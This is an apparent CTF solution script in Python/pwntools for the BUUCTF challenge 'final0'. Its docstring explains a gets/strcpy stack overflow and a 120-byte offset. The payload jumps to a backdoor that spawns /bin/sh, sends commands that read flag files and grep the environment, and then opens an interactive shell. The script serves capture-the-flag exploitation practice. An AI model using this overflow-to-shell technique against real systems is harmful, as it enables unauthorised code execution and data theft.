#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
final0 (BUUCTF) — ret2text / ret2win exploit

Vuln: sub_4007D3 does
    char v1[112];            // [rbp-0x70]
    gets(src);               // src = global @ 0x6010a0, unbounded
    strcpy(v1, src);         // unbounded copy -> stack overflow
Backdoor: sub_400789 @ 0x400789 -> puts("backdoor !!!") + system("/bin/sh")

Protections: x86-64, No PIE (0x400000), NX on, Partial RELRO, No canary, stripped.

Offset to saved RIP = 0x70 (buffer) + 8 (saved rbp) = 120 bytes.
Jump target = 0x40078a (backdoor entry+1) to skip "push rbp" so that the
`call system` sees rsp % 16 == 0 (glibc movaps alignment); ret2text to the
raw entry 0x400789 crashes inside system on misaligned stack.
"""
from pwn import *

context(arch='amd64', os='linux', log_level='info')

# --- remote target (fill in when target is up) ---
HOST = "CHANGE_ME"
PORT = 9997

BACKDOOR = 0x40078a   # sub_400789 entry+1 (skip push rbp)
OFFSET   = 120        # rbp-0x70 (112) + saved rbp (8)


def pwn():
    if HOST == "CHANGE_ME":
        io = process("./pwn")
    else:
        # CTF2/wetolink remote walks over TLS with SNI
        io = remote(HOST, PORT, ssl=True, sni=HOST)

    io.recvuntil(b"give ur message:")
    payload = b"A" * OFFSET + p64(BACKDOOR)
    io.sendline(payload)          # gets() reads whole line; strcpy stops at NUL, RIP low bytes set

    # got a shell -> grab the flag
    io.sendline(b"cat /flag* /home/*/flag* 2>/dev/null; cat flag 2>/dev/null; env | grep -i flag")
    print(io.recvrepeat(3).decode("latin-1", errors="replace"))
    io.interactive()


if __name__ == "__main__":
    pwn()
